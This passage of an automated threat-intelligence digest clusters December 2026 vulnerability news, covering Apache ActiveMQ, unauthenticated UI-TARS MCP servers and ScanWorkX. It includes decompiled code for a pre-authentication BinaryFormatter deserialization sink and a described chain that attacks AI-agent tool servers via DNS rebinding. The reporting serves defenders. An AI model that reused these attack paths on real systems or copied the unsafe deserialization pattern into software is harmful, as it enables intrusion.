- Cluster IDs: 04280dec9e, 5239d804a4
- Links:
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html#new_tab
  - https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html

### AWS vulnerability activity
- Anchor signal: AWS
- Theme key: aws
- Cluster count: 3
- Article count: 9
- Cohesion: 0.274
- Shared strong signals: AWS
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: AWS, GitHub
- Cluster IDs: 767801114e, 2be89f6355, 9862b7ec73
- Links:
  - https://aws.amazon.com/security/security-bulletins/rss/2026-238-aws/
  - https://www.elastic.co/security-labs/threat-command/cyberstrikeai-aws-intrusion-infrastructure
  - https://gbhackers.com/ansible-galaxy-breach/
  - https://www.helpnetsecurity.com/2026/12/28/pathbreak-audit-aws-privilege-escalation/
  - https://cyble.com/blog/cargo-hijack-attack-on-european-logistics/
  - https://www.stepsecurity.io/blog/ansible-galaxy-compromise-what-we-verified-how-to-check-exposure
  - https://thehackernews.com/2026/12/hackers-breached-ansible-galaxy-and.html

### CVE-2026-145459 exploitation activity
- Anchor signal: CVE-2026-145459
- Theme key: cve-2026-145459
- Cluster count: 3
- Article count: 3
- Cohesion: 0.231
- Shared strong signals: CVE-2026-145459
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - threat_categories: active_exploitation
  - affected_industries: government
  - cve_ids: CVE-2026-145459
  - urgency_signals: actively_exploited
- Cluster IDs: e434a3a1ed, 82e587a7b6, 050ed25cc0
- Links:
  - https://www.cisa.gov/news-events/alerts/2026/12/22/cisa-adds-two-known-exploited-vulnerabilities-catalog
  - https://cyber.gc.ca/en/alerts-advisories/apple-security-advisory-av26-1294
  - https://research.checkpoint.com/2026/28th-december-threat-intelligence-report-2/

### npm vulnerability activity
- Anchor signal: npm
- Theme key: npm
- Cluster count: 2
- Article count: 5
- Cohesion: 0.2
- Shared strong signals: npm
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: npm
  - urgency_signals: no_patch_yet
- Cluster IDs: 7883e0b3f5, cf0a79b1c7
- Links:
  - https://thehackernews.com/2026/12/hackers-exploit-cvss-100-bytedance-ui.html
  - https://www.stepsecurity.io/blog/open-mercato-ci-incident-maintainer-account-ci-secrets-npm
  - https://brandefense.io/security-news/ui-tars-mcp-server-vulnerability-npm-fix-gap/
  - https://www.aikido.dev/blog/vercel-eve-rce-vulnerability

### Microsoft Defender vulnerability activity
- Anchor signal: Microsoft Defender
- Theme key: microsoft-defender
- Cluster count: 2
- Article count: 4
- Cohesion: 0.273
- Shared strong signals: Microsoft Defender
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: Microsoft Defender
- Cluster IDs: a2f847710e, e30773a76a
- Links:
  - https://www.microsoft.com/en-us/security/blog/2026/12/22/defending-against-critical-json-parse-vulnerability-node-js/
  - https://www.microsoft.com/en-us/security/blog/2026/12/23/behind-the-prompts-what-agentic-attackers-own-conversations-reveal/

### zero day targeting Microsoft 365
- Anchor signal: Microsoft 365
- Theme key: microsoft-365
- Cluster count: 2
- Article count: 2
- Cohesion: 0.383
- Shared strong signals: Microsoft 365
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - threat_categories: zero_day
  - affected_products: Microsoft 365
  - urgency_signals: zero_day, no_patch_yet
- Cluster IDs: f2e4056515, e90ffbb007
- Links:
  - https://www.bleepingcomputer.com/news/security/halopsa-urges-self-hosted-users-to-go-offline-amid-zero-day-attacks/
  - https://www.watchguard.com/wgrd-red-cell/blog/red-cell-alert-halo2shell

### Microsoft Windows vulnerability activity
- Anchor signal: Microsoft Windows
- Theme key: microsoft-windows
- Cluster count: 2
- Article count: 49
- Cohesion: 0.2
- Shared strong signals: Microsoft Windows
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: Microsoft Windows
- Cluster IDs: ddab2a575f, e90ffbb007
- Links:
  - https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-122920
  - https://thehackernews.com/2026/12/microsoft-warns-of-unpatched-smb-flaw.html
  - https://www.watchguard.com/wgrd-red-cell/blog/red-cell-alert-halo2shell

### CVE-2026-138442 exploitation activity
- Anchor signal: CVE-2026-138442
- Theme key: cve-2026-138442
- Cluster count: 2
- Article count: 2
- Cohesion: 0.227
- Shared strong signals: CVE-2026-138442
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - cve_ids: CVE-2026-138442
- Cluster IDs: e434a3a1ed, c8bdc82636
- Links:
  - https://www.cisa.gov/news-events/alerts/2026/12/22/cisa-adds-two-known-exploited-vulnerabilities-catalog
  - https://cyber.gc.ca/en/alerts-advisories/servicenow-security-advisory-av26-1285

### Apple iOS/macOS vulnerability activity
- Anchor signal: Apple iOS/macOS
- Theme key: apple-ios-macos
- Cluster count: 2
- Article count: 2
- Cohesion: 0.2
- Shared strong signals: Apple iOS/macOS
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: Apple iOS/macOS
- Cluster IDs: e434a3a1ed, b7e79ea5ed
- Links:
  - https://www.cisa.gov/news-events/alerts/2026/12/22/cisa-adds-two-known-exploited-vulnerabilities-catalog
  - https://www.openwall.com/lists/oss-security/2026/12/24/12#new_tab

### Palo Alto Networks vulnerability activity
- Anchor signal: Palo Alto Networks
- Theme key: palo-alto-networks
- Cluster count: 2
- Article count: 4
- Cohesion: 0.2
- Shared strong signals: Palo Alto Networks
- Member CVEs: (none)
- Also targets: (none)
- Dominant features:
  - affected_products: Palo Alto Networks
- Cluster IDs: 9925bbbce7, dbc68855af
- Links:
  - https://security.paloaltonetworks.com/CVE-2026-111497
  - https://cyberscoop.com/palo-alto-networks-to-acquire-terra-security-agentic-offensive-ai/
  - https://unit42.paloaltonetworks.com/rmm-abuse-threat-hunting/

## Forward signals

### Novelty
- Novel cves: 5
  - CVE-2025-66414 (first seen via The Hacker News at 2026-12-29T07:50:25+00:00, cluster 7883e0b3f5)
  - CVE-2026-77359 (first seen via The Hacker News at 2026-12-29T07:50:25+00:00, cluster 7883e0b3f5)
  - CVE-2026-81735 (first seen via The Hacker News at 2026-12-29T07:50:25+00:00, cluster 7883e0b3f5)
  - CVE-2026-95855 (first seen via The Hacker News at 2026-12-29T07:50:25+00:00, cluster 7883e0b3f5)
  - CVE-2026-62895 (first seen via Embrace the Red at 2026-12-29T06:17:26+00:00, cluster bf8129cadd)
- Novel actors: 0
- Novel products: 0

### Velocity bursts (0)

### Leading edge (0)

### Convergence (15)
- Pair: CVE-2025-66414 + GitHub (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2025-66414 + npm (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-77359 + GitHub (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-77359 + npm (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-81735 + GitHub (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-81735 + npm (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-95855 + GitHub (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-95855 + npm (cluster 7883e0b3f5, first observation: True)
- Pair: CVE-2026-125615 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-139968 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-144980 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-152654 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-155261 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-156441 + SonicWall (cluster a52d8b18c0, first observation: True)
- Pair: CVE-2026-156442 + SonicWall (cluster a52d8b18c0, first observation: True)

### Drift (0)

### Persistence (6)
- cve_ids: CVE-2026-109618 (weeks observed: 7, cluster 9925bbbce7)
- cve_ids: CVE-2026-109619 (weeks observed: 7, cluster 9925bbbce7)
- cve_ids: CVE-2026-111497 (weeks observed: 7, cluster 9925bbbce7)
- actor_attribution: Lazarus (weeks observed: 4, cluster d7e33e5409)
- cve_ids: CVE-2026-90436 (weeks observed: 4, cluster fd65644d22)
- cve_ids: CVE-2026-142748 (weeks observed: 3, cluster 2165a5e8e2)

### Tier inversion (10)
- **Hackers Exploit CVSS 10.0 ByteDance UI-TARS Flaw Still Unpatched in 3 npm Packages**
  - Cluster: 7883e0b3f5
  - Primary source: The Hacker News
  - Strong signals: CVE-2025-66414, CVE-2026-77359, CVE-2026-81735, CVE-2026-95855
- **Elevation of Privilege Vulnerability in Azure Arc SQL Server (CVE-2026-62895)**
  - Cluster: bf8129cadd
  - Primary source: Embrace the Red
  - Strong signals: CVE-2026-62895, CVE-2026-69577
- **CVE-2026-158040 - Code execution via loading of bundled precompiled classes in Amazon Deep Java Library**
  - Cluster: 767801114e
  - Primary source: AWS Security Bulletins
  - Strong signals: CVE-2026-158040
- **CVE-2026-70127 Windows Domain Name Service Remote Code Execution Vulnerability**
  - Cluster: 4175f40ce9
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-111294, CVE-2026-69266, CVE-2026-69510, CVE-2026-69620, CVE-2026-70127, CVE-2026-70167, CVE-2026-71336, CVE-2026-71352, CVE-2026-72940, CVE-2026-72982, CVE-2026-85809, CVE-2026-85814, CVE-2026-88115
- **CVE-2026-122920 Windows Kernel Elevation of Privilege Vulnerability**
  - Cluster: ddab2a575f
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-108403, CVE-2026-119829, CVE-2026-122920, CVE-2026-50333, CVE-2026-50451, CVE-2026-54115, CVE-2026-56172, CVE-2026-59127, CVE-2026-61359, CVE-2026-61939, CVE-2026-62688, CVE-2026-62695, CVE-2026-62748, CVE-2026-62783, CVE-2026-65787, CVE-2026-69270, CVE-2026-69283, CVE-2026-69301, CVE-2026-69314, CVE-2026-69331, CVE-2026-69368, CVE-2026-69447, CVE-2026-69470, CVE-2026-69532, CVE-2026-69582, CVE-2026-69619, CVE-2026-69625, CVE-2026-69841, CVE-2026-69875, CVE-2026-69896, CVE-2026-69918, CVE-2026-70054, CVE-2026-70583, CVE-2026-70584, CVE-2026-71334, CVE-2026-72934, CVE-2026-83634, CVE-2026-83650, CVE-2026-83895, CVE-2026-84018, CVE-2026-85318, CVE-2026-85365, CVE-2026-85829, CVE-2026-85834, CVE-2026-88134, CVE-2026-96016, CVE-2026-96912
- **CVE-2026-142748 .NET Framework Remote Code Execution Vulnerability**
  - Cluster: 2165a5e8e2
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-142748
- **CVE-2026-111497 Portfolio Status: Impact of Brotli Vulnerability (CVE-2026-111497) on Palo Alto Networks Products (Severity: CRITICAL)**
  - Cluster: 9925bbbce7
  - Primary source: Palo Alto Networks Security Advisories
  - Strong signals: CVE-2026-109618, CVE-2026-109619, CVE-2026-111497
- **CVE-2026-70252 Virtual Hard Disk (VHD) Miniport Driver Elevation of Privilege Vulernability**
  - Cluster: 0a764470b3
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-70252
- **CVE-2026-96921 Windows Message Queuing Queue Manager Information Disclosure Vulnerability**
  - Cluster: da64625564
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-69572, CVE-2026-69591, CVE-2026-69618, CVE-2026-69675, CVE-2026-70294, CVE-2026-96921
- **CVE-2026-83685 Windows Internet Key Exchange (IKE) Extension Denial of Service Vulnerability**
  - Cluster: 929cf2117b
  - Primary source: Microsoft Security Update Guide
  - Strong signals: CVE-2026-69342, CVE-2026-83685

## Clusters

### Cluster 04280dec9e — score 41

- Title: Critical Apache ActiveMQ Classic vulnerability allows unauthenticated remote code execution on brokers with reachable WebSocket connectors.
- Source: Security Risk Advisors (detection_response_operations)
- Published: 2026-12-29T02:07:34+00:00
- Link: https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html#new_tab
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-149118

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- cve_ids: CVE-2026-137445, CVE-2026-149118, CVE-2026-149146
- urgency_signals: actively_exploited, no_patch_yet, preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_2_operator

#### Primary article taxonomy
- threat_categories: active_exploitation
- cve_ids: CVE-2026-149118, CVE-2026-149146, CVE-2026-137445
- urgency_signals: actively_exploited, preauth_unauth, no_patch_yet
- content_type: vulnerability_disclosure
- confidence_tier: tier_2_operator

#### Summary

```
A critical vulnerability in Apache ActiveMQ Classic (CVE-2026-149118) allows unauthenticated remote code execution on brokers with reachable WebSocket connectors, with patches available and no reported exploitation in the wild. The post Critical Apache ActiveMQ Classic vulnerability allows unauthenticated remote code execution on brokers with reachable WebSocket connectors. appeared first on Security Risk Advisors .
```

#### Full body

```
Critical Apache ActiveMQ Flaw Allows Unauthenticated RCE on Brokers with WebSockets Enabled  Swati Khandelwal  Dec 28, 2026 Vulnerability / Software Security A critical flaw in the Apache ActiveMQ Classic message broker can allow an attacker to run code without logging in on any installation that keeps a WebSocket connector enabled and reachable. The fixed releases, 5.19.13 and 6.4.1, were already out when Apache disclosed the flaw over the weekend, alongside 11 advisories for Apache Airflow provider packages. The vulnerability, tracked as CVE-2026-149118 , affects versions 5.14.0 through 5.19.12 and 6.0.0 through 6.4.0. The project rates it critical, and the CVE record carries no CVSS score yet. A crafted connection request can make the broker load configuration the attacker controls, and the broker processes that request before it checks who is connecting. Passwords and access rules do not stop an attack, and any resulting code would run with the privileges of the broker process. In its security advisory , the project said a WS or WSS connector must be enabled and reachable for an attack to work, and that WebSocket transport is "disabled by default in the standard broker configuration." It credits security researcher Kimheng Lim, under the handle scarface, with the find. The shipped defaults have not always had the connector off. The 5.19.6 and 6.2.5 configurations define the connector as active and listening on port 61614 across all interfaces. In 5.19.7 and 6.2.6 the same line is commented out, under a note that the extra transports are off by default to reduce the attack surface, and the files shipped with 5.19.12 and 6.4.0 keep it off. An administrator who kept a configuration file from those releases through later upgrades can still have the connector enabled, regardless of which version the broker runs now. The version number alone does not say whether a broker can be attacked. The effective configuration and who can access the connector's port determine that. A broker on 5.19.13 or 6.4.1 is fixed, whichever configuration it carries, so the check matters most for brokers that are not patched yet and whose operators assume WebSockets are off. Both fixed versions shipped late last week, according to the project's release announcements . The advisory names no workaround. But an attack needs a reachable connector, so disabling an unneeded WS or WSS connector, or restricting which clients can reach it, closes that path until the update is in place. Searches by The Hacker News found no public reports of attacks exploiting the flaw, and CISA's Known Exploited Vulnerabilities catalog had no entry for it as of today. ActiveMQ has been a target before. An earlier ActiveMQ flaw was added to that catalog on April 17, amid active exploitation. The flaw is one of 17 CVE records Apache published for ActiveMQ Classic over the same weekend. One of them, CVE-2026-149146, rated important, allows an authenticated subscriber to receive messages from topics it has no permission to read via wildcard durable subscriptions. The new releases check the subscriber's permissions when a newly created topic attaches to its subscription. For reactivated subscriptions, a separate advisory calls for enabling the opt-in WildcardAuthorizationPlugin, which the upgrade does not enable by default. Airflow Provider Fixes The Apache Airflow project published 11 advisories for nine of its provider packages over the weekend, all listed in its advisory index . Providers are separately versioned add-on packages, so a deployment is affected only where it uses one, and each fix is a separate package update. In the Keycloak provider, default roles let a Viewer read the audit log, Variable values and Connection details (CVE-2026-137445). The flaw affects versions 0.7.2 through 0.14.0, and only single-team deployments that set up permissions with the provider's command line tool under its AFFIRMATIVE decision strategy. Version 0.15.0 narrows the roles, and existing
```

#### Corroborating sources (1)

- **Security Risk Advisors** (detection_response_operations)
  - Title: Critical Apache ActiveMQ Classic vulnerability allows unauthenticated remote code execution on brokers with reachable WebSocket connectors.
  - Published: 2026-12-29T02:07:34+00:00
  - Link: https://thehackernews.com/2026/12/critical-apache-activemq-flaw-allows.html#new_tab
  - Summary: A critical vulnerability in Apache ActiveMQ Classic (CVE-2026-149118) allows unauthenticated remote code execution on brokers with reachable WebSocket connectors, with patches available and no reported exploitation in the wild. The post Critical Apache ActiveMQ Classic vulnerability allows unauthenticated remote code execution on brokers with reachable WebSocket connectors. appeared first on Security Risk Advisors .

### Cluster 7883e0b3f5 — score 31

- Title: Hackers Exploit CVSS 10.0 ByteDance UI-TARS Flaw Still Unpatched in 3 npm Packages
- Source: The Hacker News (cyber_news_breach_reporting)
- Published: 2026-12-29T07:50:25+00:00
- Link: https://thehackernews.com/2026/12/hackers-exploit-cvss-100-bytedance-ui.html
- Fetch status: ok
- Member count: 4
- Corroborating source count: 3
- Strong signals: CVE-2026-81735, npm

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation
- affected_products: GitHub, npm
- cve_ids: CVE-2025-66414, CVE-2026-77359, CVE-2026-81735, CVE-2026-95855
- urgency_signals: actively_exploited, critical_cvss, no_patch_yet
- content_type: incident_report, news_report
- confidence_tier: tier_4_news, tier_5_chatter

#### Primary article taxonomy
- threat_categories: active_exploitation
- affected_products: npm, GitHub
- cve_ids: CVE-2026-81735, CVE-2025-66414, CVE-2026-95855, CVE-2026-77359
- urgency_signals: actively_exploited, no_patch_yet, critical_cvss
- content_type: news_report
- confidence_tier: tier_4_news

#### Summary

```
A maximum-severity security flaw impacting ByteDance UI-TARS, an open-source artificial intelligence (AI) agent, has come under active exploitation in the wild. The vulnerability, tracked as CVE-2026-81735 (CVSS score: 10.0), is a case of missing authentication for a critical function that could allow arbitrary command execution as the user running the server. According to Pluto Security,
```

#### Full body

```
Hackers Exploit CVSS 10.0 ByteDance UI-TARS Flaw Still Unpatched in 3 npm Packages  Ravie Lakshmanan  Dec 29, 2026 Artificial Intelligence / Vulnerability A maximum-severity security flaw impacting ByteDance UI-TARS , an open-source artificial intelligence (AI) agent, has come under active exploitation in the wild. The vulnerability, tracked as CVE-2026-81735 (CVSS score: 10.0), is a case of missing authentication for a critical function that could allow arbitrary command execution as the user running the server. According to Pluto Security, which discovered and reported the flaw in June 2026, ByteDance merged a patch for the issue on GitHub, but never ported that fix to npm. As of November 9, 2026, the open-source GitHub project has been archived. It has over 4,100 forks and 39,600 stars. "In HTTP mode, the MCP [Model Context Protocol] servers that ship with UI-TARS-desktop listen on every network interface and never ask for credentials," security researchers Yotam Perkal and Avishai Gonen said. As a result, successful exploitation of the flaw could allow an attacker to obtain a shell or access to files on the server. Given that an MCP server exposes tools like "run_command" or "run_script," an attacker could leverage this behavior, coupled with the lack of authentication, to remotely execute commands. To make matters worse, npm packages related to UI-TARS still ship a vulnerable version, as the GitHub fix only helps users who build directly from source - mcp-http-server (version 1.2.4) @agent-infra/mcp-server-commands (version 1.2.29) @agent-infra/mcp-server-filesystem (version 1.2.29) Users are also installing these packages. Between the CVEs' publication on August 27, 2026, and December 26, 2026, npm recorded 11,481 downloads of the command server and 12,721 downloads of the filesystem server. Pluto said it also discovered a second Domain Name System (DNS) rebinding vulnerability (GHSA-h392-jwjc-v348, CVSS score: 9.6) that could be exploited to run commands on a server that listens only on localhost. DNS rebinding is an attack that tricks a browser into treating an external domain and an internal IP address, such as localhost, as the same origin. In other words, the DNS rebinding vulnerability could be abused by a malicious web page to communicate with a local MCP server listening on localhost ("127.0.0[.]1") and potentially interact with the exposed tool functionality. This, in turn, is made possible owing to the fact that the server does not properly validate the HTTP Host header. While both Google Chrome and Mozilla Firefox have built-in protections against DNS rebinding, they are only enforced for requests that attempt to cross the boundary from the public internet to the private network. A web page that's already hosted inside the private network can still reach the localhost service, as can malicious browser extensions. This is not the first time DNS rebinding bugs have been flagged across the MCP ecosystem. In December 2025, the maintainers of the official MCP TypeScript software development kit (SDK) disclosed that it does not enable DNS rebinding protection by default for HTTP-based servers ( CVE-2025-66414 , CVSS score: 7.6). "The version used here has that protection, but only if the developer turns it on," Pluto Security said. "This server never does." The vulnerability remains unpatched as of writing, although ByteDance implemented host validation to address the same bug class in its Agent TARS CLI server in September 2026. Similar vulnerabilities have also been identified in CircleCI's @circleci/mcp-server-circleci ( CVE-2026-95855 , CVSS score: 9.0) and jupyter-mcp-server ( CVE-2026-77359 , CVSS score: 9.3). In a hypothetical attack scenario, an attacker could chain both vulnerabilities to move from one machine to another - Use the DNS rebinding vulnerability via a crafted web page on Firefox 152 to run a command on a target machine. The command exploits CVE-2026-81735 to run another command on the MCP ser
```

#### Corroborating sources (3)

- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Hackers Exploit CVSS 10.0 ByteDance UI-TARS Flaw Still Unpatched in 3 npm Packages
  - Published: 2026-12-29T07:50:25+00:00
  - Link: https://thehackernews.com/2026/12/hackers-exploit-cvss-100-bytedance-ui.html
  - Summary: A maximum-severity security flaw impacting ByteDance UI-TARS, an open-source artificial intelligence (AI) agent, has come under active exploitation in the wild. The vulnerability, tracked as CVE-2026-81735 (CVSS score: 10.0), is a case of missing authentication for a critical function that could allow arbitrary command execution as the user running the server. According to Pluto Security,
- **StepSecurity** (software_supply_chain)
  - Title: Open Mercato CI Incident: A Compromised Maintainer Account and a GitHub App Targeted Seven Repositories, Exposing npm and Signing Secrets
  - Published: 2026-12-28T00:30:42+00:00
  - Link: https://www.stepsecurity.io/blog/open-mercato-ci-incident-maintainer-account-ci-secrets-npm
  - Summary: A compromised maintainer account and an Open Mercato GitHub App printed CI secrets, including npm tokens and signing keys, into public GitHub Actions logs across seven repositories. Who is exposed and what to do.
- **Brandefense** (vendor_research_secondary)
  - Title: UI-TARS MCP Servers Exposed While npm Fix Remains Unreleased
  - Published: 2026-12-29T10:56:20+00:00
  - Link: https://brandefense.io/security-news/ui-tars-mcp-server-vulnerability-npm-fix-gap/
  - Summary: Pluto reports exploitation of CVE-2026-81735 while the source fix remains absent from npm packages. Check installed code, live HTTP listeners, and the separate rebinding risk.

### Cluster cd4ff681b1 — score 30

- Title: CVE-2026-113805, CVE-2026-113806, CVE-2026-113807: Cloud Inventory / ScanWorkX / Multiple CVEs
- Source: Rapid7 (offensive_vulnerability_research)
- Published: 2026-12-22T17:17:56+00:00
- Link: https://www.rapid7.com/blog/post/ve-cve-2026-113805-cve-2026-113806-cve-2026-113807-cloud-inventory-scanworkx
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-113805, CVE-2026-113806, CVE-2026-113807

#### Cluster taxonomy (union across members)
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-113805, CVE-2026-113806, CVE-2026-113807
- urgency_signals: preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_offensive_research

#### Primary article taxonomy
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-113805, CVE-2026-113806, CVE-2026-113807
- urgency_signals: preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_offensive_research

#### Summary

```
Overview While performing continuous red-teaming exercises through Vector Command , Rapid7 Intelligence discovered three vulnerabilities in the ScanWorkX software: an unauthenticated deserialization leading to RCE, an unauthenticated arbitrary file write, and an unauthenticated directory read. Product description ScanWorkX is a barcode-driven warehouse solution to help facilitate production picking operations. Impact The main deserialization vulnerability allows for an unauthenticated attacker to submit a crafted packet to the ScanWorkX service running on port 20001 to trigger code execution in the context of the service account running the ScanWorkX service on the host. Additionally, the file write vulnerability allows an unauthenticated attacker to write any arbitrary file type to the server. The directory read also allows unauthenticated attackers to list directory contents on the server. Credit This vulnerability was discovered by Jared Carpenter, Security Consultant at Rapid7, and
```

#### Full body

```
Vulnerability Disclosure CVE-2026-113805, CVE-2026-113806, CVE-2026-113807: Cloud Inventory / ScanWorkX / Multiple CVEs Jared Carpenter Dec 22, 2026 | Last updated on Dec 22, 2026 | 7 min read DISCOVER RAPID7 MDR CVE-2026-113805, CVE-2026-113806, CVE-2026-113807: Cloud Inventory / ScanWorkX / Multiple CVEs Table of contents CVE-2026-113805, CVE-2026-113806, CVE-2026-113807: Cloud Inventory / ScanWorkX / Multiple CVEs DISCOVER RAPID7 MDR Table of contents Overview While performing continuous red-teaming exercises through Vector Command , Rapid7 Intelligence discovered three vulnerabilities in the ScanWorkX software: an unauthenticated deserialization leading to RCE, an unauthenticated arbitrary file write, and an unauthenticated directory read. Product description ScanWorkX is a barcode-driven warehouse solution to help facilitate production picking operations. Impact The main deserialization vulnerability allows for an unauthenticated attacker to submit a crafted packet to the ScanWorkX service running on port 20001 to trigger code execution in the context of the service account running the ScanWorkX service on the host. Additionally, the file write vulnerability allows an unauthenticated attacker to write any arbitrary file type to the server. The directory read also allows unauthenticated attackers to list directory contents on the server. Credit This vulnerability was discovered by Jared Carpenter, Security Consultant at Rapid7, and is being disclosed in accordance with Rapid7's vulnerability disclosure policy . Technical analysis CVE-2026-113805: Deserialization via ‘GetLabelArchive’ function leading to potential RCE Root cause: The <LabelArchive> handler deserializes attacker-controlled bytes with BinaryFormatter , an inherently unsafe serializer, with no type restriction and no authentication. The dispatcher routes to it by element name alone, so the sink is pre-authentication. Relevant decompiled code A crafted XML document structure can be submitted to the ScanWorkX service running on port 20001. A user can include a serialized payload in the XML document’s body targeting the label archive loading functionality. The submitted XML document containing the serialized payload flows through three functions across two assemblies: the network dispatcher in Listener.dll , and the archive loader plus its deserialization helper in AXInterface.dll . Each is shown separately below. 1. Listener.dll — NetworkListener.Listener.GetLabelArchive(XmlDocument) private XmlDocument GetLabelArchive(XmlDocument requestDoc) { XmlElement xmlElement = requestDoc.GetElementsByTagName("LabelArchive")[0] as XmlElement; // [1] SerializeLabelData serializeLabelData = LabelArchive.Load(xmlElement.InnerText); // [2] return requestDoc; } At [1], the handler pulls the attacker-supplied inner text of the <LabelArchive> element straight out of the request. At [2], it passes that text into LabelArchive.Load . 2. AXInterface.dll — AXInterface.LabelArchive.Load(string) public static SerializeLabelData Load(string serializedData) // [3] { return (SerializeLabelData)StringToObject(serializedData); } At [3], Load is a thin pass-through. It forwards the attacker string directly to StringToObject and casts the result, adding no validation of its own. 3. AXInterface.dll — AXInterface.LabelArchive.StringToObject(string) public static object StringToObject(string base64EncodedValue) { byte[] array = Convert.FromBase64String(base64EncodedValue); // [4] using MemoryStream memoryStream = new MemoryStream(array, 0, array.Length); memoryStream.Write(array, 0, array.Length); memoryStream.Position = 0L; return new BinaryFormatter().Deserialize(memoryStream); // [5] <-- SINK } At [4], StringToObject base64-decodes the attacker string into a byte array and wraps it in a MemoryStream . At [5], those attacker-controlled bytes are handed to BinaryFormatter().Deserialize with no SerializationBinder or type restriction. The object graph is instantiated from attacker data, triggeri
```

#### Corroborating sources (1)

- **Rapid7** (offensive_vulnerability_research)
  - Title: CVE-2026-113805, CVE-2026-113806, CVE-2026-113807: Cloud Inventory / ScanWorkX / Multiple CVEs
  - Published: 2026-12-22T17:17:56+00:00
  - Link: https://www.rapid7.com/blog/post/ve-cve-2026-113805-cve-2026-113806-cve-2026-113807-cloud-inventory-scanworkx
  - Summary: Overview While performing continuous red-teaming exercises through Vector Command , Rapid7 Intelligence discovered three vulnerabilities in the ScanWorkX software: an unauthenticated deserialization leading to RCE, an unauthenticated arbitrary file write, and an unauthenticated directory read. Product description ScanWorkX is a barcode-driven warehouse solution to help facilitate production picking operations. Impact The main deserialization vulnerability allows for an unauthenticated attacker to submit a crafted packet to the ScanWorkX service running on port 20001 to trigger code execution in the context of the service account running the ScanWorkX service on the host. Additionally, the file write vulnerability allows an unauthenticated attacker to write any arbitrary file type to the server. The directory read also allows unauthenticated attackers to list directory contents on the server. Credit This vulnerability was discovered by Jared Carpenter, Security Consultant at Rapid7, and

### Cluster a52d8b18c0 — score 28

- Title: CISA Adds Three Known Exploited Vulnerabilities to Catalog
- Source: CISA Advisories (government_authoritative)
- Published: 2026-12-28T12:00:00+00:00
- Link: https://www.cisa.gov/news-events/alerts/2026/12/28/cisa-adds-three-known-exploited-vulnerabilities-catalog
- Fetch status: ok
- Member count: 4
- Corroborating source count: 3
- Strong signals: CVE-2026-139968, CVE-2026-152654, CVE-2026-155261, SonicWall

#### Cluster taxonomy (union across members)
- affected_industries: government
- affected_products: SonicWall
- cve_ids: CVE-2026-125615, CVE-2026-139968, CVE-2026-144980, CVE-2026-152654, CVE-2026-155261, CVE-2026-156441, CVE-2026-156442
- content_type: news_report
- confidence_tier: tier_1_government, tier_4_news

#### Primary article taxonomy
- affected_industries: government
- affected_products: SonicWall
- cve_ids: CVE-2026-139968, CVE-2026-152654, CVE-2026-155261
- content_type: news_report
- confidence_tier: tier_1_government

#### Summary

```
CISA has added three new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-139968 Six Apart Movable Type Code Injection Vulnerability CVE-2026-152654 SonicWall SMA1000 Appliances Authentication Bypass Using an Alternate Path or Channel Vulnerability CVE-2026-155261 Rocket Software Rocket Terminal Emulator Missing Authentication for Critical Function Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) liste
```

#### Full body

```
